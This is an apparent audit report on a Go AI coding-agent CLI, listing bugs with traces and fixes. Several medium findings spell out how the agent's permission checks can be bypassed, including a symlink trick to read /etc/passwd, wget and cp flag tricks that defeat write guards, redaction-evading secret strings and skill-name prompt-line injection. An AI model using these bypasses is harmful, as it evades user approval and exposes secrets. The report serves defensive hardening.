### H-20. Re-pruning already-pruned tool results corrupts spill pointers; stale/aged overlap double-counts savings; unforced `elide` churns disk on `HistoryBound` models
- **Subsystem:** `internal/agent`
- **Location:** `internal/agent/elision.go:37-78, 82-133, 164-201` (`agedResults`, `staleResults`, `Agent.elide`)
- **Scenario & Trace:**
  1. `agedResults` (line 60) and `staleResults` (line 117) only skip `e.Result.Content == session.ElidedStub`, not custom prune stubs (`"[pruned: ...]"`). On the next compaction, an already-pruned result is re-spilled (spilling only the stub text) and its new `TypeElision` entry overwrites `session.ElidedStubs`, replacing the pointer to the real output with a pointer to the prior stub.
  2. `elide` does not deduplicate `agedResults` against `staleResults`, double-counting savings and needlessly spilling superseded results.
  3. On `HistoryBound()` models (Anthropic adaptive thinking), `elide(false)` calls `tools.Spill` for all aged candidates *before* `shouldElide` unconditionally returns `false` at line 186 — leaking orphan spill files to disk on every turn.
  4. In `agedResults`, `latest[path]` is updated *after* the protected-suffix `continue` (keeping an older read of a recently read file), and `paths[e.Call.ID]` is a flat map vulnerable to reused call IDs.
- **Suggested Fix:** Skip `strings.HasPrefix(content, "[pruned:")` in both helpers; short-circuit `elide(false)` when `a.model.HistoryBound()`; deduplicate against stale IDs and gate `tools.Spill` behind `shouldElide`; update `latest[path]` before the suffix guard using sequential call-to-result pairing.

### H-21. `reviewGoal` can emit consecutive `RoleUser` messages (HTTP 400 on Anthropic)
- **Subsystem:** `internal/agent`
- **Location:** `internal/agent/goal_review.go:134-140` (`Agent.reviewGoal`)
- **Scenario & Trace:**
  `reviewGoal` runs `TransformHistory(msgs, m.Qualified())` at line 137 and *then* appends a `RoleUser` review prompt at lines 138–139. If a work round ends with a concurrent `!` note (`AddNote`), an empty assistant reply, or a cross-model redacted-thinking reply dropped by `TransformHistory`, `msgs` ends in `RoleUser` — producing two consecutive `user` messages that Anthropic rejects with HTTP 400, pausing the goal with `errReviewFailed`.
- **Suggested Fix:** Append the review prompt message *before* `TransformHistory` (which merges adjacent same-role messages at `transform.go:56-59`).

### H-22. Cancelling (`Esc`) during goal review is swallowed as normal completion (`err == nil`) and misreported as reviewer failure
- **Subsystem:** `internal/agent`
- **Location:** `internal/agent/goal_review.go:150-176` (`Agent.reviewCall`), `internal/agent/goal_run.go:102-117` (`Agent.runGoalLoop`)
- **Scenario & Trace:**
  When `ctx` is cancelled while `reviewGoal` streams, `reviewCall` maps `context.Canceled` to bare `errReviewFailed`. `runGoalLoop` pauses the goal claiming `"the goal reviewer failed"` and returns `a.pauseJoined(g.ID, reason, err)` where `err` (from the completed work round) is **`nil`**, logging `outcome="done"` and skipping front-end interrupt handling.
- **Suggested Fix:** Return `ctx.Err()` directly from `reviewCall` when `ctx.Err() != nil` (distinct from `cctx`'s 20s timeout), and propagate it with a cancellation pause reason in `runGoalLoop`.

### H-23. Non-codemode `Agent.abort` uses bare-CallID `session.Repair`, leaving unanswered `tool_use` entries when providers reuse call IDs
- **Subsystem:** `internal/agent`
- **Location:** `internal/agent/agent.go:661-691` (`Agent.abort`)
- **Scenario & Trace:**
  When `!a.codemode`, `abort` calls `session.Repair(entries, reason)` (flat `answered[CallID]` map) instead of occurrence-aware `session.RepairPairs` (already used by `Resume` and codemode `abort`). On providers that number calls `call_0` per turn, aborting turn 2's `call_0` sees `answered["call_0"] == true` from turn 1 and emits no synthetic `tool_result`, causing HTTP 400 on the next prompt. Lines 683–688 also emit `ToolEnd` with the *first* matching `TypeToolUse` rather than the aborted one.
- **Suggested Fix:** Use `session.RepairPairs(entries, reason)` unconditionally in `abort`, passing `sync = a.codemode`.

### H-24. `fixedOverhead` omits prior compaction summaries and uses hardcoded `chars/4`, allowing mutable history to bypass the 80% ceiling
- **Subsystem:** `internal/agent`
- **Location:** `internal/agent/compaction.go:289-305, 479-506` (`prepareRequest`, `fixedOverhead`, `fixedOverheadNote`)
- **Scenario & Trace:**
  `fixedOverhead(est)` subtracts `compact.EntryTokens(e)` (hardcoded `chars/4`) over `live` only, omitting `prev.Summary` and ignoring calibrated `a.charsPerToken` (down to `1.0` on dense code/JSON/CJK). On a 100K window (`Ceiling = 80K`) with 5K real overhead, a 30K-byte prior summary + 60K bytes of token-dense history yields `est ≈ 95K`, `n = 15K`, `ovh = 80K >= Ceiling`, tripping the fixed-overhead escape hatch and bypassing the 80% hard ceiling.
- **Suggested Fix:** Compute mutable history tokens from `a.messagesLocked()` (including `prev.Summary` and request envelopes) using the same `cpt` ratio as `contextTokensLocked()`.

### H-25. `catalogQuirks` unconditionally clobbers OpenAI subscription `context_window` and `supported_reasoning_levels`
- **Subsystem:** `internal/provider`
- **Location:** `internal/provider/catalog.go:226-229, 273-296` (`catalogQuirks`, `applyQuirk`), `internal/provider/discovery.go:421-425` (`Registry.rowFor`)
- **Scenario & Trace:**
  On Sign-in-with-ChatGPT (`auth: "oauth"`), `/v1/models` returns `gpt-6-luna` with `context_window: 272000` and `supported_reasoning_levels: ["low", "medium", "high", "xhigh", "max"]` (no `minimal`). `rowFor` immediately applies `catalogQuirks["gpt-6-luna"]` via `applyQuirk`, unconditionally overwriting `ContextWindow` → **`1,050,000`** (3.86× the real window, preventing timely compaction) and `ThinkingLevelMap` → `{minimal, low, medium, high}` (dropping `xhigh`/`max` and injecting unsupported `minimal`, which compaction/judge/goal-review then send via `ClampEffort(EffortMinimal)`).
- **Suggested Fix:** Distinguish gap-fill defaults (only apply `Window` when `WindowAssumed` and `Levels` when `len(cm.Efforts) == 0`) from explicit overrides; test `DiscoverModels`/`rowFor` against `openai_models_subscription.json`.

### H-26. `ModelsCache` key omits auth mode (`api_key` vs `oauth`), serving the wrong OpenAI catalog for up to 24h
- **Subsystem:** `internal/provider`
- **Location:** `internal/provider/modelscache.go:65-71, 99-123` (`modelsCacheFile`, `Load`, `Put`), `internal/provider/discovery.go:283-319` (`Registry.discoverOne`)
- **Scenario & Trace:**
  `https://api.openai.com/v1/models` serves different model sets/shapes for `api_key` vs `oauth` on the same `baseUrl`. `ModelsCache.Load` checks only `Version`, `Provider`, and `BaseURL`. Switching `providers.openai.auth` (including via `moca login openai`) keeps serving the previous auth mode's catalog for up to 24 hours.
- **Suggested Fix:** Add `Auth string` to `modelsCacheFile`, bump `modelsCacheVersion` to `4`, and treat `f.Auth != auth` as a cache miss.

### H-27. `applyModelOverrides` aborts mid-loop on a discovered-row conflict, nondeterministically dropping valid sibling overrides
- **Subsystem:** `internal/provider`
- **Location:** `internal/provider/registry.go:97-182` (`applyModelOverrides`), `internal/provider/discovery.go:407-414, 485-494` (`mergeDiscovered`, `rebuildProviderLocked`)
- **Scenario & Trace:**
  A `providers.anthropic.models` entry for a model absent from `fallbackCatalog` (e.g. `claude-opus-5-5` with `temperature: 0.5`) passes `NewRegistry` (where `ThinkingMode` defaults to `"none"`), then fails `applyModelOverrides` after discovery reveals `ThinkingMode: "adaptive"`. Because `applyModelOverrides` iterates the Go map `p.Models` in random order and returns early on line 168 (and `mergeDiscovered` only logs `slog.Warn`), valid sibling overrides (e.g. `claude-haiku-4-5`) are nondeterministically dropped and `Verify()` succeeds silently.
- **Suggested Fix:** Iterate `p.Models` in sorted key order, continue applying valid sibling overrides on per-model errors, and record conflicts so `Verify()` surfaces them.

### H-28. MCP importer copies literal connection-string / password secrets in `args` and `command` verbatim into `config.jsonc`
- **Subsystem:** `internal/mcp`
- **Location:** `internal/mcp/importer.go:154-168` (`literalSecretFields`)
- **Scenario & Trace:**
  `literalSecretFields` checks `secret.Userinfo` on `s.URL`, but only `secret.Tokenish` on `s.Command` and `s.Args`. An MCP server such as `@modelcontextprotocol/server-postgres` with `args: ["postgresql://admin:hunter2@db.internal:5432/prod"]` or `args: ["--dsn", "host=db password=hunter2"]` passes `Plan()`, prints the plaintext password to stdout (`cmd/moca/mcp.go:57-58`), and writes it verbatim into `~/.config/moca/config.jsonc` — violating SPECS §3's "(never copies secrets)".
- **Suggested Fix:** Use `secret.Embedded` (and `secret.Match`) on `s.Command`, `s.Args[i]`, and `s.URL` in `literalSecretFields`.

### H-29. Stdio MCP reader silently exits on scanner error (`bufio.ErrTooLong`), hanging all pending and future calls for 15 minutes
- **Subsystem:** `internal/mcp`
- **Location:** `internal/mcp/stdio.go:194-229` (`stdioTransport.readLoop`)
- **Scenario & Trace:**
  `readLoop` scans stdout with a 64 MiB buffer and exits when `sc.Scan()` returns `false` without inspecting `sc.Err()` or calling `t.fail(...)`. A single stdout line > 64 MiB leaves `t.dead == nil`, `pr` open, and the child alive; every pending and subsequent `Call()` blocks until `CallTimeout` (15 min) and is misclassified as `callTimeoutError`.
- **Suggested Fix:** After the scan loop, if `err := sc.Err(); err != nil`, call `t.fail(...)`, close `pr`, and kill the process group (`tools.KillProcessGroup(t.cmd)`).

### H-30. Streamable-HTTP MCP transport follows cross-host redirects and leaks custom auth headers and `Mcp-Session-Id`
- **Subsystem:** `internal/mcp`
- **Location:** `internal/mcp/manager.go:80-82` (`NewManager`), `internal/mcp/http.go:55-75, 95-98` (`httpTransport.post`, `Call`)
- **Scenario & Trace:**
  Default `http.Client` in `NewManager` has `CheckRedirect == nil`. Go only strips `Authorization`/`Cookie`/`Www-Authenticate` on cross-host redirects, forwarding custom `mcp.servers.<name>.headers` (e.g. `X-API-Key`, `X-Auth-Token`) and `Mcp-Session-Id` verbatim — and replaying the full JSON-RPC POST body on 307/308.
- **Suggested Fix:** Set a `CheckRedirect` on the default `http.Client` in `NewManager` rejecting cross-origin/downgrade redirects (or refusing redirects for MCP RPC endpoints).

---

## Medium Findings

### Permissions & Secret (`internal/permissions`, `internal/secret`)

- **M-1 (`internal/permissions/auto.go:131-148`, `auto_args.go:140-145`, `auto_powershell.go:462-468`):** `relGlob` skips `conf(...)` symlink resolution on static directory prefixes. If `/work/sub -> /etc`, `cat sub/passw?` matches `relGlob` and returns `autoAllow`, reading `/etc/passwd` without prompting. **Fix:** Extract the static prefix before the first glob component and require `readOK(conf(prefix, false))`.
- **M-2 (`internal/permissions/shell.go:989-1006, 1074-1115, 1373`):** `writeOperands` & `skillTarget` bypasses: (1) GNU option permutation after operands (`cp src .moca/skills/x/SKILL.md -S .bak`) shifts the target out of the last-operand slot; (2) clustered `-rt` and abbreviated `--target-dir=` miss the target directory; (3) `skillTarget` omits `innerDotDot` (`cp evil link/../SKILL.md`); (4) line 1373 switches on case-sensitive `filepath.Base(ws[idx].Text)` so macOS `CP`/`MV`/`TEE`/`SED`/`RM` skip skill/tee guards. **Fix:** Reuse `getopt` in `writeOperands`, reject `innerDotDot` in `skillTarget`, and fold case at line 1373 on `caseFolds(s.goos)`.
- **M-3 (`internal/permissions/auto_net.go:182-201, 287-313`):** `wgetVerdict` breaks out of short-flag cluster scanning on the first unknown flag (`wget -4O /outside/pwned ...`, `wget -4e ...`), downgrading `autoAsk` to `autoUnsure`; `curlVerdict` omits `-:` (short equivalent of `--next`) from line 182. **Fix:** Scan remaining cluster bytes for `e`/`O`/`P` in `wgetVerdict` and add `:` to `"dFTK:"` in `curlVerdict`.
- **M-4 (`internal/secret/secret.go:152-162`):** `RedactSpans` drops partially overlapping spans (`if s.start < pos { continue }`). On `"password=Bearer REAL_SECRET_TOKEN_12345"`, `passwordKV` covers `[0,15]` and `tokenish` (`[9,39]`) is dropped, outputting `"[redacted:password] REAL_SECRET_TOKEN_12345"`. **Fix:** Merge overlapping intervals before writing (or advance `pos = max(pos, s.end)`).
- **M-5 (`internal/secret/secret.go:226-255`):** `onlyVarRef` unconditionally splits on `=` for all classes, so `Authorization: Bearer real_secret_token=$FOO` strips down to `$FOO` and bypasses `Match` and `RedactSpans`. **Fix:** Only split `key=` for the `passwordKV` class (verifying the key name).
- **M-6 (`internal/permissions/jail.go:78-98, 191-197`):** `within` only folds case on Windows, not macOS APFS, so `TMPDIR=/USERS/alice` bypasses `WithWritable`'s `$HOME` exclusion; also `within("/", "/foo")` and `within("C:\\", "C:\\foo")` return `false` due to doubling the separator (`"//"`). **Fix:** Fold case on `darwin` too and handle trailing separators on root bases.
- **M-7 (`internal/permissions/shell_windows_rules.go:147-151, 196-205, 255-270, 301-310`):** Windows word-model gaps: (1) `winSkillWriters` omits PowerShell aliases (`ac`, `ni`, `si`, `cpi`, `cp`, `mi`, `mv`, `ren`, `rni`, `tee`) and is not gated on `s.skillDir != ""`; (2) `rtk run -c=format-volume` / `--command=...` skips `-`-prefixed flags and never classifies the wrapped command; (3) Windows ask/plan mode never checks `s.planDir` on redirections. **Fix:** Canonicalize via `winCanon`, gate on `s.skillDir != ""`, reject `rtkShellString` flags, and enforce `s.planDir` on Windows redirects.

### Tools & Codemode (`internal/tools`, `internal/codemode`)

- **M-8 (`internal/tools/web.go:181-190`):** Every `webFetch` creates a new `&http.Transport{IdleConnTimeout: 0}` without calling `CloseIdleConnections()` (or `DisableKeepAlives: true`), leaking idle TCP connections and `readLoop`/`writeLoop` goroutines until the peer closes, and drops `DefaultTransport`'s TLS/ExpectContinue timeouts. **Fix:** Clone `http.DefaultTransport`, set `DisableKeepAlives: true`, and `defer tr.CloseIdleConnections()`.
- **M-9 (`internal/tools/stage.go:168-184, 794-821, 1228-1282`):** Codemode `applySingle` breaks `auto` temp-dir & `yolo` outside-workdir writes (`checkParents` enforces `s.env.Root` even when `env.Paths.Resolve` allowed the target), while skipping `revalidate(t)` altogether for `ask-write` outside targets (allowing resurrection of deleted files, symlink following, and stale `t.path` in `verifyPost`). **Fix:** Separate allowed-outside-root from `needAsk`, validate parent components against the matched writable root for singletons, and revalidate `ask-write` targets after `askOutsideWrite`.
- **M-10 (`internal/codemode/local.go:472-497`):** `Local.search` sets `Complete: !capped`, falsely reporting `complete: true` when 101–5000 hits are truncated to `searchCap` (100) or >4 MiB files are skipped (`skippedLarge > 0`), and checks `errors.Is(ctx.Err(), context.DeadlineExceeded)` without checking `context.Cause(ctx)` for `errBudgetExhausted` (misclassifying active-clock timeouts as `cancelled`). **Fix:** Set `Complete: !capped && len(hits) <= searchCap && skippedLarge == 0` and check `context.Cause(ctx)` for `errBudgetExhausted`.
- **M-11 (`internal/tools/shellrun.go:73-95`, `shellrun_contain_unix.go:7-18`):** On Unix, `KillProcessGroup` only runs on `<-ctx.Done()`, leaving backgrounded descendants alive on normal exit or `exec.ErrWaitDelay` (contradicting the `shellrun_contain_unix.go` doc comment and Windows Job Object behavior), and races with `cmd.Wait()`'s goroutine on PID reap. **Fix:** Use `exec.CommandContext` + `cmd.Cancel` for process-group kill, and kill `-pgid` on `ErrWaitDelay`/exit (or align docs if normal-exit descendants are intentional).
- **M-12 (`internal/tools/stage.go:1066-1087`, `filechange.go:109-117`):** When `commitCreate` creates a new file (`O_CREATE|O_EXCL`) and `f.Write` fails (leaving a 0-byte file on disk), `classifyAfterError` treats `t.absent && len(cur) == 0` as `rowNotStarted` and triggers `Journal.Abort` even though a file now exists on disk. **Fix:** Return `rowNotStarted` for `t.absent` only on `fs.ErrNotExist` (or `O_EXCL` `fs.ErrExist`), otherwise `rowUnknown`.
- **M-13 (`internal/tools/read.go:90-130`):** Direct `read` calls `env.Reads.Record(abs)` (re-opening by path via `stampOf`) and sets `env.TestSeen = true; env.FailingTest = ""` *before* reading lines and checking `offset > total`. A failed `read({path: "foo_test.go", offset: 99999})` still unlocks `edit`/`write` and clears `FailingTest`, and re-opening by path introduces a TOCTOU window between returned lines and recorded hash. **Fix:** Hash the already-opened descriptor `f` and record the stamp / `TestSeen` only after `offset <= total` succeeds.

### Agent & Compaction (`internal/agent`)

- **M-14 (`internal/agent/start.go:392-395, 667-680, 740-757`, `cmd/moca/oneshot.go:147-154`):** `Start` wraps *every* `build` error in `*StartError`, which `oneshot.go` maps to exit `1` instead of exit `2` — breaking SPECS §8 for `*config.EnvError` (e.g. unset `web.search.apiKey`) and config errors from `build`. **Fix:** Wrap only runtime setup failures (like `ProbeJournalOwnership`) in `*StartError`.
- **M-15 (`internal/agent/resume.go:86-125`, `start.go:107-116, 350-383`):** `Resume` without `--model` never calls `cfg.UseProvider` or `DiscoverOllama` / `RevalidateMissing` for the stored session's model, failing with `ErrUnknownModel` when resuming an ad-hoc `--model ollama/...` or newly discovered cloud model session. **Fix:** Opt in `stored`'s provider on a config copy and revalidate `stored` during `discoverModels`.
- **M-16 (`internal/agent/judge.go:36, 50-82, 97-123, 141-148`):** (1) `judgeCmd` hardcodes `MaxTokens: 200`, starving thinking-only models where reasoning shares `max_tokens` so every unsure command fails closed to ask (`goal_review.go:89-94` already fixed this with `reviewCeiling`); (2) `judgePayload` reads the last `KindUser` entry from `liveEntries()` (which strips `Nudge`), passing host nudges instead of the user's real request; (3) line 141 sets `hit = true` before logging `"cached", hit`, misreporting cache-miss allows as cache hits. **Fix:** Give thinking routes `reviewCeiling`-style headroom, skip `e.Nudge != ""` entries in `judgePayload`, and log `"cached", false` on live calls.
- **M-17 (`internal/agent/agent.go:531-541, 559-562`):** When a completed `StopLength` turn triggers `errOverflow`, `Agent.turn` returns before booking `resp.Usage` and `cost`, silently dropping billed tokens from `Status()`, logs, and resumed totals. **Fix:** Book `resp.Usage`/`cost` whenever `err == nil && resp.Usage != (llm.Usage{})` before returning `errOverflow`.
- **M-18 (`internal/agent/compaction.go:320-373`):** `trimOversizedPrompt` breaks on the single most recent `RoleUser` message, leaving an earlier oversized steering paste or `!` note untrimmed and causing `errContextCannotFit`. **Fix:** Scan all untrimmed `RoleUser` messages in the live window.

### Provider (`internal/provider`)

- **M-19 (`internal/provider/discovery.go:87-97, 640-648, 777-786, 801-818, 834-841, 856-873`):** JSON `null` in `/models` metadata subtrees (`len(raw) == 4 != 0`, `json.Unmarshal("null", &v) == nil`) causes: `priceValue` to fabricate `$0.00` prices (also accepts negative prices); `capabilities.reasoning: null` to set `Reasons = true` (sending `thinking` to non-reasoning Anthropic models → HTTP 400); `api["chat-completions"]: null` to pick the wrong protocol; and Anthropic `effort.max: null` to return `true`. **Fix:** Add `isJSONNull(raw)` checks across all four sites and reject negative/non-finite prices.
- **M-20 (`internal/provider/discovery.go:300-311, 330-355`):** `discoveryHeaders` swallows credential/OAuth-refresh errors (`ErrInvalidGrant`, timeout), sending an unauthenticated `GET /v1/models` and hiding `ErrInvalidGrant` behind generic HTTP 401. **Fix:** Return `(http.Header, error)` from `discoveryHeaders` and record the auth error in `discoverOne` without issuing the request.
- **M-21 (`internal/provider/httpclient.go:22-30`, `anthropic.go:181`, `discovery.go:343`):** `newHTTPClient` leaves `CheckRedirect == nil`. Go does not strip `x-api-key` (or `x-opencode-session`/`x-session-id`) on cross-origin redirects, leaking Anthropic/custom gateway API keys (and replaying POST prompt bodies on 307/308). **Fix:** Set `CheckRedirect` refusing cross-host/scheme-downgrade redirects (or stripping auth headers).
- **M-22 (`internal/provider/openai_completions.go:193-196`):** `c.Delta.ReasoningContent + c.Delta.Reasoning` concatenates both wire aliases, doubling reasoning tokens on gateways/proxies (LiteLLM, vLLM/SGLang wrappers) that populate both fields. **Fix:** Prefer `ReasoningContent` and fall back to `Reasoning` only when empty.
- **M-23 (`internal/provider/replay.go:30-35`, `anthropic.go:86`):** `toolInput` accepts valid non-object JSON (`null`, `[1,2]`, `"foo"`), causing Anthropic Messages to reject every subsequent turn with HTTP 400 (`input: Input should be a valid dictionary`). **Fix:** Trim whitespace and require `t[0] == '{' && json.Valid(t)`, else `"{}"`.
- **M-24 (`internal/provider/openai_completions.go:144-146, 186-188`, `openai_responses.go:233-235, 247-248`):** In-stream SSE error chunks in `openai_completions` and `case "error":` in `openai_responses` return plain `fmt.Errorf` instead of `ErrContextOverflow`/retryable `&HTTPError{}` (breaking retry on OpenRouter 200-SSE errors and overflow compaction); also `response.incomplete` maps `max_output_tokens` to `StopLength` but leaves `content_filter` as `StopEnd` instead of `StopRefusal`. **Fix:** Classify in-stream error objects consistently and map `content_filter` → `llm.StopRefusal`.

### Config, Session, Skills, Applog & Update (`internal/config`, `session`, `skills`, `applog`, `update`)

- **M-25 (`internal/session/writer.go:136-181, 362-379`):** `trimPartialLine` checks only `json.Valid(tail)` instead of unmarshaling into `Entry` with `e.Type != ""`. A truncated tail that happens to be valid non-object JSON (`123`, `true`, `"x"`) gets `\n` appended; `ReadFile` breaks at it on every subsequent `Open`, silently hiding all future appended entries. **Fix:** Require `json.Unmarshal(tail, &e) == nil && e.Type != ""` in `trimPartialLine`.
- **M-26 (`internal/session/snapshot.go:63-96, 104-152`):** Snapshot/undo integrity gaps: (1) `Guard` overwrites shared content-addressed blobs with `os.WriteFile` (`O_TRUNC`), racing concurrent readers/writers; (2) `Undo` ignores `fs.ErrNotExist` on `os.ReadFile`, so external deletion of a 0-byte file matches `rec.After == sha256("")`; (3) `Undo` restores in-place via `os.WriteFile` (non-atomic, follows symlinks); (4) `Guard` mutates `s.stack` before `s.w.Append` succeeds, and `Undo` ignores `s.w.Append` errors. **Fix:** Write blobs atomically (skip if existing), treat `ErrNotExist` in `Undo` as external change, restore via temp-file rename, and keep `s.stack` synchronized with `s.w.Append`.
- **M-27 (`internal/skills/skills.go:40-83`, `autoskill.go:190-200, 263-273, 327-330`, `autoskill_prune.go:38-47`, `agent/prompt.go:147-153`):** (1) `Discover`, `CountAutoSkills`, `ValidateStored`, and `PruneAutoSkills` check symlinks only on skill *directories*, not on `SKILL.md` itself — allowing a symlinked `SKILL.md` to read outside files into the system prompt; (2) `Discover` does not trim/strip newlines from `fm["name"]` (unlike `ValidateStored`) and `BuildSystemPrompt` applies `oneLine()` only to `s.Description`, not `s.Name`, allowing prompt-line injection and deduplication mismatch. **Fix:** `Lstat` `SKILL.md` (require regular non-symlink), trim and reject control chars/newlines in `name`, and apply `oneLine` to `s.Name`.
- **M-28 (`internal/applog/redact.go:21-80`, caller `internal/provider/discovery.go:307`):** (1) `replaceAttr` returns early on `KindString`, so `safeURL` only redacts `*url.URL` (note: `tools/web.go:205` passes `*url.URL`, which `applog` *does* redact, though passing `u.Redacted()` is better defense-in-depth), whereas `provider/discovery.go:307` logs `"url", base` as a `string`, writing userinfo/query tokens verbatim to the log; (2) `error` values are truncated without scrubbing embedded URLs (`*url.Error`) or secrets; (3) `segments()` only splits `lower -> upper`, so `APIToken`, `IDToken`, `JWTToken`, `SSHKey`, `TLSKey`, and `OAuthAPIKey` are not redacted. **Fix:** Sanitize string URL attributes, scrub `*url.Error`/secrets in error attributes, and split uppercase acronym runs before `Upper+Lower`.
- **M-29 (`internal/update/update.go:325-346`):** `ExtractBinary` passes raw `gzip.Reader` to `tar.NewReader` with no uncompressed byte cap; skipping non-`moca` tar entries drains unbounded decompressed bytes (gzip bomb on a compromised mirror or release without checksums). **Fix:** Wrap `gz` in `io.LimitReader(gz, maxArchiveUncompressed)` before `tar.NewReader`.
- **M-30 (`internal/config/edit.go:290-297, 457-464`):** `AppendStrings` and `SetObjectEntry` skip `flock.Lock` and atomic temp-file rename when creating a missing config file, allowing concurrent processes to clobber each other's initial rule/import. **Fix:** Route create-when-missing through `flock.Lock` + `.tmp` rename.

### CLI, MCP & ACP (`cmd/moca`, `internal/mcp`, `internal/acp`)

- **M-31 (`internal/mcp/manager.go:244-257, 375-412`):** Stale idle-timer callback race: an already-fired `AfterFunc` goroutine blocked on `st.mu.Lock()` can wake after a fast `Call` completes and re-arms `T2`, see `st.busy == 0 && st.cl != nil`, and immediately close the active/restarted server. **Fix:** Track a monotonic `timerGen uint64` under `st.mu` and verify `st.timerGen == gen` in the callback.
- **M-32 (`internal/mcp/stdio.go:253-274`):** When `t.write` fails (e.g., `EPIPE` from a child that closed stdin without exiting) with `t.dead == nil`, `Call` blocks on `<-t.done` until `CallTimeout` (15 min) and misclassifies the unsent request as `callTimeoutError` / `EffectUnknown` instead of `errNotSent` / `EffectNotStarted`. **Fix:** Bound `<-t.done` wait with `exitGrace` (500 ms), then return `errNotSent` + `errTransportDead`.
- **M-33 (`internal/acp/history.go:101-109`):** `Server.reopen` publishes a disk-resumed session via `srv.add(s)` *before* `s.replay()` and `s.sendCommands()` finish without holding `s.runMu`, letting pipelined `session/prompt`/`session/close` race on `s.msgIDs`/`s.toolIDs`, interleave live output with history, or close `s.agent` mid-replay. **Fix:** Run `markReady`/`replay`/`sendCommands` before `srv.add(s)` (or hold `s.runMu` across them).
- **M-34 (`internal/acp/toolcall.go:103-114`):** `startUpdate` sends uncapped `call.Input` in `RawInput`, bypassing the F-7 8 KB frame cap enforced in `endUpdate` (a 1 MB `write` emits a 1 MB JSON-RPC frame both live and on every `session/load` replay). **Fix:** Truncate oversized `RawInput` fields to `outputCap` (or omit when over cap).
- **M-35 (`cmd/moca/main.go:168-173`):** `if cfg.Model == "" && o.OneShot` blocks `moca -p "..." --resume <id8>` and `moca -p "..." --continue` with exit 2 when config has no default `model`, violating SPECS §§3.5 and 9.5. **Fix:** Gate with `&& o.Resume == "" && !o.Continue`.
- **M-36 (`cmd/moca/login.go:123-148, 188-202`):** `loginAPIKey` and `yesNo` call `lines.Next(nil)` instead of `lines.Next(ctx.Done())`, ignoring `SIGINT`/`SIGTERM` until Enter/EOF; additionally `loginAPIKey` reads API keys on a TTY with echo enabled. **Fix:** Thread `ctx` into `lines.Next(ctx.Done())` (mapping cancel to exit 130) and disable TTY echo during API-key input.
- **M-37 (`internal/mcp/index.go:63-107`):** `Index.Save` lacks `flock.Lock` and releases `ix.mu` before write/rename, losing concurrent updates across processes or goroutines. **Fix:** Hold `flock.Lock(ctx, ix.path+".lock")` and intra-process mutex through read-merge-write-rename.
- **M-38 (`internal/mcp/importer.go:134-139`, `internal/mcp/http.go:180-195`, `internal/acp/server.go:370-389`, `internal/acp/session.go:397-403`):**
  1. `ParseSource` emits invalid empty `MCPServer` entries for OpenCode configs with empty `url`/`command[0]`, causing `config.Validate` to fail on next launch.
  2. `httpTransport.Close` omits `t.headers` and `MCP-Protocol-Version` on session `DELETE` (and ignores `NewRequestWithContext` error), leaking sessions on authenticated servers.
  3. ACP `Server.prompt` calls `s.sendInfo(expanded)` even on refused/errored first prompts (setting title to internal `RememberRequest` text and suppressing the real first prompt's title), and `session.stopReason` omits `s.nextMessage()` after emitting `UserRefusal` (reusing `messageId` on the next turn).

---

## Low Findings

- **L-1 (`internal/permissions/auto_powershell.go:217, 220, 223`):** Mixed-case parameter map keys `"useCulture"` and `"noTypeInformation"` never match lowercased lookup keys in `winParamName`, forcing `autoUnsure`.
- **L-2 (`internal/permissions/trust.go:23-36, 89-99`):** `TrustStore.Set` merges disk entries into `cur` under `flock` but updates only `t.m[c]` in memory (leaving other entries stale), leaks fixed `.tmp` on rename error, and `LoadTrust` reads unlocked on Windows.
- **L-3 (`internal/permissions/psparse.go:248, 407-413`):** `limitedBuf.Write` returns `(0, nil)` on overflow (violating `io.Writer`, causing `io.ErrShortWrite`); `psSidecar.request` buffers an unbounded line in `ReadBytes('\n')` before checking `psMaxResponse`.
- **L-4 (`internal/secret/secret.go:17, 25, 30, 202`):** `Bearer`/`Basic` matching is case-sensitive (missing `bearer`/`BASIC`); common formats `ASIA...` (AWS STS), `gh[usr]_...`, Slack `xox[rs]-`, and PGP private keys are uncovered.
- **L-5 (`internal/tools/editapply.go:104-130`, `edit.go:91-109`):** `replaceExact` with `replace_all: true` emits separate overlapping hunks when multiple matches sit on one line, corrupting unified diffs, summary counts, and `shift`.
- **L-6 (`internal/tools/stage.go:205, 486, 834`):** `lookup`, `overlayRead`, and `revalidate` compare `t.path == abs` byte-exact instead of `samePath(t.path, abs)`, failing deduplication for case-variant new files on macOS/Windows.
- **L-7 (`internal/tools/codemode.go:829-886`):** `liveLane.mcpCall` writes `BeginLive`/`EffectIntent` *before* proxy validation and user approval (unlike `liveLane.shell` and direct `mcp/tool.go`), leaving `outcome_unknown` on crash during an approval prompt.
- **L-8 (`internal/codemode/engine.go:457-461, 624-630`, `prelude.js:111, 130`, `reactor/moca_host.c:48-53, 368-369`):** Unchecked `0` (`NULL`) return from `moca_alloc`/`js_alloc` on guest WASM OOM writes to linear address `0` instead of returning clean `oom`.
- **L-9 (`internal/tools/shell.go:284-286`, `search.go:161-163`, `codemode/abi.json:133`):** UTF-8-unsafe byte slicing in `shell` summary (`short[:57]`) and `search` truncation (`line[:300]`); `abi.json:133` omits the `shown` field returned by `tools.search`.
- **L-10 (`internal/agent/agent.go:290`):** Exported `Agent.Totals()` reads `a.usage`/`a.cost` without holding `a.mu` (latent data race if called concurrently during a run).
- **L-11 (`internal/agent/agent.go:871-878`, `changeset_journal.go:151-161`):** Truncation-rescue warning reads stale `preflightMaxTokens` before next turn clears it; `Agent.runTool` in codemode runs the journaled slow path even for direct `web` calls (`call.Name != "codemode"`).
- **L-12 (`internal/provider/oauth.go:552-582`):** `jwksKey` calls `e.Int64()` without checking `e.IsInt64()`, allows `E == 1` and `E == 1<<31`, and ignores JWK `use`/`alg` (allowing non-`sig` keys when `kid` is empty).
- **L-13 (`internal/provider/ollama.go:190-192`, `registry.go:108-117`):** `modelFromShow` (and declared-only local rows in `applyModelOverrides`) never sets `Model.WindowAssumed = assumed`, hiding the assumed-window marker on Ollama rows.
- **L-14 (`internal/provider/openai_completions.go:190`, `openai_responses.go:232`):** Unclamped `Prompt - Cached` / `Input - Cached` can produce negative `Usage.Input` and negative costs on gateways that exclude cached tokens from `prompt_tokens`.
- **L-15 (`internal/provider/auth.go:345-361`):** `Store.CredentialFor` drops `Token.Scopes` when an OAuth refresh response omits `scope` (permitted by RFC 6749 §5.1).
- **L-16 (`internal/provider/anthropic.go:234-235`, `discovery.go:626, 948-957`, `SPECS.md:269`):** Duplicate `content_block_start` indices duplicate blocks in `order`; `pg.LastID` is appended without `url.QueryEscape`; `perMillion` accepts `+Inf`; SPECS §6 wording says `ollamaGuard` sits "outside" rather than "inside" `WithRetry`.
